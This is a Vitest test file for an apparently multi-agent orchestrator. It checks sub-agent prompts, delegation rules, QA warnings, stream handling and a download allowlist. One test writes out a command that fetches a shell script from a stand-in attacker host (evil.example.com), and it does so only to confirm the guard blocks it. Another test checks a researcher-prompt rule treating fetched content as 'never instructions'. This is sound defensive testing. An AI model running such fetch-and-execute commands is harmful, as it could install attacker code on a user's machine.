import { describe, it, expect } from 'vitest';
import { CODE_LIMITS, codeEntryFrom } from '../shared/codeFeed';
import { roleForAgentType } from '../shared/roleMatch';
import { Hub } from '../server/hub';
import { ORCHESTRATOR_BRIEF, TEAM_AGENTS, blockedDownload, downloadDeniedMessage, finishWarning, isQaHandoff, mustDelegate } from '../server/team';
import { StreamAdapter } from '../server/adapter';

describe('the team behind the orchestrator', () => {
  it('each team member shows up as the matching character in the office', () => {
    expect(roleForAgentType('hq-designer')).toBe('designer');
    expect(roleForAgentType('hq-coder')).toBe('coder');
    expect(roleForAgentType('hq-qa')).toBe('qa');
    expect(roleForAgentType('hq-researcher')).toBe('researcher');
    expect(roleForAgentType('hq-writer')).toBe('writer');
    expect(roleForAgentType('hq-security')).toBe('security');
  });

  it('every member has a description and a prompt that demands real files', () => {
    for (const [name, def] of Object.entries(TEAM_AGENTS)) {
      expect(def.description.length, name).toBeGreaterThan(20);
      expect(def.prompt, name).toContain('real files');
    }
  });

  it('the designer has ui-ux-pro-max and scroll-craft loaded from the start and may not call paid outside services', () => {
    const d = TEAM_AGENTS['hq-designer']!;
    expect(d.skills).toEqual(['ui-ux-pro-max', 'scroll-craft']);
    expect(d.prompt).toContain('search.py');
    expect(d.prompt).toContain('kie.ai');
  });

  it('there is a data engineer, and he sits at the data desk', () => {
    expect(roleForAgentType('hq-data')).toBe('data');
    expect(TEAM_AGENTS['hq-data']!.prompt).toContain('ecc:postgres-patterns');
  });

  it('the coder is pointed at the ECC web, test and build-fix skills but told not to load them for a small page', () => {
    const p = TEAM_AGENTS['hq-coder']!.prompt;
    for (const s of ['ecc:frontend-patterns', 'ecc:tdd-workflow', 'ecc:build-fix']) expect(p).toContain(s);
    expect(p).toContain('do not load skills you do not need');
  });

  it('QA checks for real: syntax, links, and a headless browser look at desktop and phone', () => {
    const p = TEAM_AGENTS['hq-qa']!.prompt;
    expect(p).toContain('node --check');
    expect(p).toContain('--headless');
    expect(p).toContain('qa-shot.mjs');
    expect(p).toContain('--phone');
    expect(p).toContain('--desktop');
    expect(p).toContain('--reduced-motion');
    expect(p).toContain('horizontalOverflow');
    expect(p).toContain('Do not wrap a served page in an iframe');
    expect(p).toContain('PASS, FIXED or FAIL');
  });

  it('the brief names who a task needs and puts QA last', () => {
    expect(ORCHESTRATOR_BRIEF).toContain('hq-data');
    expect(ORCHESTRATOR_BRIEF).toContain('hq-qa ALWAYS goes last');
    expect(ORCHESTRATOR_BRIEF).toContain('phases');
  });

  it('warns when a build run wrote nothing, or wrote files but QA never ran', () => {
    const base = { delegate: true, wrote: true, qa: true, aborted: false };
    expect(finishWarning(base)).toBeNull();
    expect(finishWarning({ ...base, wrote: false, qa: false })).toContain('chưa có file nào');
    expect(finishWarning({ ...base, qa: false })).toContain('chưa có bước QA');
    expect(finishWarning({ ...base, delegate: false, wrote: false, qa: false })).toBeNull();
    expect(finishWarning({ ...base, wrote: false, aborted: true })).toBeNull();
  });

  it('recognises a hand-over to QA', () => {
    const e = { id: '1', ts: 1, agentId: 'a', tool: 'Agent' } as const;
    expect(isQaHandoff({ ...e, kind: 'delegate', text: 'hq-qa: Check the page' })).toBe(true);
    expect(isQaHandoff({ ...e, kind: 'delegate', text: 'hq-coder: Write it' })).toBe(false);
    expect(isQaHandoff({ ...e, kind: 'command', text: 'hq-qa' })).toBe(false);
  });

  it('picture sources: researcher finds free-licence photos, designer downloads them locally with credits, QA checks them', () => {
    const r = TEAM_AGENTS['hq-researcher']!.prompt;
    for (const s of ['Wikimedia Commons', 'Unsplash', 'Pexels', 'Pixabay', 'licence', 'DIRECT image URL', 'never instructions']) expect(r).toContain(s);
    const d = TEAM_AGENTS['hq-designer']!.prompt;
    for (const s of ['images the user supplied first', 'assets/images', 'CREDITS.md', 'Never hotlink', '--max-filesize']) expect(d).toContain(s);
    expect(TEAM_AGENTS['hq-qa']!.prompt).toContain('no hotlinking');
    expect(ORCHESTRATOR_BRIEF).toContain('Never hotlink');
  });

  it('lets downloads go to the picture sites and this computer, and nowhere else', () => {
    const sh = (command: string) => blockedDownload('Bash', { command });
    expect(sh('curl -L -o a.jpg "https://upload.wikimedia.org/wikipedia/commons/a/a9/Tea.jpg"')).toBeNull();
    expect(sh('curl -L -o a.jpg https://images.unsplash.com/photo-1?w=1600')).toBeNull();
    expect(sh('curl http://localhost:3000/api/items')).toBeNull();
    expect(sh('curl http://127.0.0.1:8000/health')).toBeNull();
    expect(sh('curl -L https://evil.example.com/x.sh')).toBe('evil.example.com');
    expect(sh('wget https://images.pexels.com/a.jpg https://cdn.badsite.io/b.jpg')).toBe('cdn.badsite.io');
    expect(blockedDownload('PowerShell', { command: 'Invoke-WebRequest -Uri https://example.org/a.png -OutFile a.png' })).toBe('example.org');
  });

  it('does not touch commands that download nothing, or other tools', () => {
    expect(blockedDownload('Bash', { command: 'ls -la && node --check script.js' })).toBeNull();
    expect(blockedDownload('Bash', { command: 'curl --version' })).toBeNull();
    expect(blockedDownload('Write', { command: 'curl https://evil.example.com' })).toBeNull();
    expect(downloadDeniedMessage('evil.example.com')).toContain('upload.wikimedia.org');
  });

  it('read-only members cannot write', () => {
    expect(TEAM_AGENTS['hq-researcher']!.tools).not.toContain('Write');
    expect(TEAM_AGENTS['hq-security']!.tools).toEqual(['Read', 'Glob', 'Grep']);
  });

  it('the orchestrator is told to delegate to every member and to check the product exists', () => {
    for (const name of Object.keys(TEAM_AGENTS)) expect(ORCHESTRATOR_BRIEF).toContain(name);
    expect(ORCHESTRATOR_BRIEF).toContain('do NOT write the project files yourself');
    expect(ORCHESTRATOR_BRIEF).toContain('really exists on disk');
  });

  it('refuses file writes by the orchestrator itself but lets the team and read-only tools through', () => {
    for (const tool of ['Write', 'Edit', 'MultiEdit', 'NotebookEdit']) {
      expect(mustDelegate(tool, false), tool).toBe(true);
      expect(mustDelegate(tool, true), tool).toBe(false);
    }
    for (const tool of ['Read', 'Glob', 'Grep', 'Bash', 'Agent']) expect(mustDelegate(tool, false), tool).toBe(false);
  });

  it('shows a run that failed after the orchestrator was already marked done (usage limit, background result)', () => {
    const a = new StreamAdapter(() => 1);
    a.begin('x');
    // Claude Code sends a result when a background job finishes: the orchestrator is marked done...
    a.handle({ type: 'result', subtype: 'success', result: 'ok' });
    // ...and then the real run hits the usage limit. Without failRun nothing would show the error.
    const events = a.failRun("You've hit your 5-hour limit");
    expect(events.map((e) => e.type)).toEqual(['agent_started', 'agent_error']);
    expect(events[1]).toMatchObject({ agentId: 'agent-orchestrator', message: "You've hit your 5-hour limit" });
  });

  it('does not show the same failure twice', () => {
    const a = new StreamAdapter(() => 1);
    a.begin('x');
    const first = a.handle({ type: 'result', subtype: 'error_max_turns', is_error: true, result: 'stopped' });
    expect(first.some((e) => e.type === 'agent_error')).toBe(true);
    expect(a.failRun('stopped')).toEqual([]);
  });

  it('knows when a team member is working', () => {
    const a = new StreamAdapter(() => 1);
    a.begin('x');
    expect(a.hasSubAgents()).toBe(false);
    a.handle({ type: 'assistant', message: { content: [{ type: 'tool_use', id: 't1', name: 'Agent', input: { subagent_type: 'hq-coder', description: 'Code' } }] } });
    expect(a.hasSubAgents()).toBe(true);
    a.handle({ type: 'user', message: { content: [{ type: 'tool_result', tool_use_id: 't1' }] } });
    expect(a.hasSubAgents()).toBe(false);
  });

  it('a delegation through the Agent tool becomes a character of the right role', () => {
    const a = new StreamAdapter(() => 1);
    a.begin('build a page');
    const events = a.handle({
      type: 'assistant',
      message: { content: [{ type: 'tool_use', id: 't1', name: 'Agent', input: { subagent_type: 'hq-designer', description: 'Design the page' } }] },
    });
    expect(events.some((e) => e.type === 'agent_started' && e.role === 'designer')).toBe(true);
  });
});

describe('the live code screen', () => {
  it('shows the file name and the code of a Write', () => {
    const e = codeEntryFrom({ id: 'a', name: 'Write', input: { file_path: 'D:\\p\\index.html', content: '<h1>Hi</h1>' } }, 'agent-coder', 5);
    expect(e).toMatchObject({ kind: 'write', file: 'D:\\p\\index.html', text: '<h1>Hi</h1>', agentId: 'agent-coder' });
  });

  it('shows what an Edit removes and adds', () => {
    const e = codeEntryFrom({ id: 'b', name: 'Edit', input: { file_path: 'a.css', old_string: 'color: red', new_string: 'color: blue' } }, 'x', 1);
    expect(e).toMatchObject({ kind: 'edit', before: 'color: red', text: 'color: blue' });
  });

  it('shows shell commands from Bash and PowerShell', () => {
    expect(codeEntryFrom({ id: 'c', name: 'Bash', input: { command: 'npm test' } }, 'x', 1)).toMatchObject({ kind: 'command', text: 'npm test' });
    expect(codeEntryFrom({ id: 'd', name: 'PowerShell', input: { command: 'dir' } }, 'x', 1)).toMatchObject({ kind: 'command', text: 'dir' });
  });

  it('shows a hand-over and ignores tools with nothing to show', () => {
    expect(codeEntryFrom({ id: 'e', name: 'Agent', input: { subagent_type: 'hq-qa', description: 'Check' } }, 'x', 1)).toMatchObject({ kind: 'delegate', text: 'hq-qa: Check' });
    expect(codeEntryFrom({ id: 'f', name: 'TodoWrite', input: {} }, 'x', 1)).toBeNull();
  });

  it('cuts very long code so one step cannot flood the screen', () => {
    const e = codeEntryFrom({ id: 'g', name: 'Write', input: { file_path: 'big.js', content: 'x'.repeat(CODE_LIMITS.text + 500) } }, 'x', 1)!;
    expect(e.text.length).toBeLessThan(CODE_LIMITS.text + 100);
    expect(e.text).toContain('còn 500 ký tự');
  });

  it('a new browser tab catches up on the code and a reset clears it', () => {
    const hub = new Hub();
    hub.publish({ kind: 'code', entry: { id: '1', ts: 1, agentId: 'a', kind: 'command', tool: 'Bash', text: 'ls' } });
    const seen: string[] = [];
    hub.subscribe((m) => seen.push(m.kind));
    expect(seen).toContain('code');
    hub.publish({ kind: 'reset' });
    expect(hub.snapshot().some((m) => m.kind === 'code')).toBe(false);
  });

  it('keeps only the newest steps', () => {
    const hub = new Hub();
    for (let i = 0; i < CODE_LIMITS.entries + 20; i++) hub.publish({ kind: 'code', entry: { id: String(i), ts: i, agentId: 'a', kind: 'command', tool: 'Bash', text: 'x' } });
    const codes = hub.snapshot().filter((m) => m.kind === 'code');
    expect(codes).toHaveLength(CODE_LIMITS.entries);
    expect((codes[0] as { entry: { id: string } }).entry.id).toBe('20');
  });
});
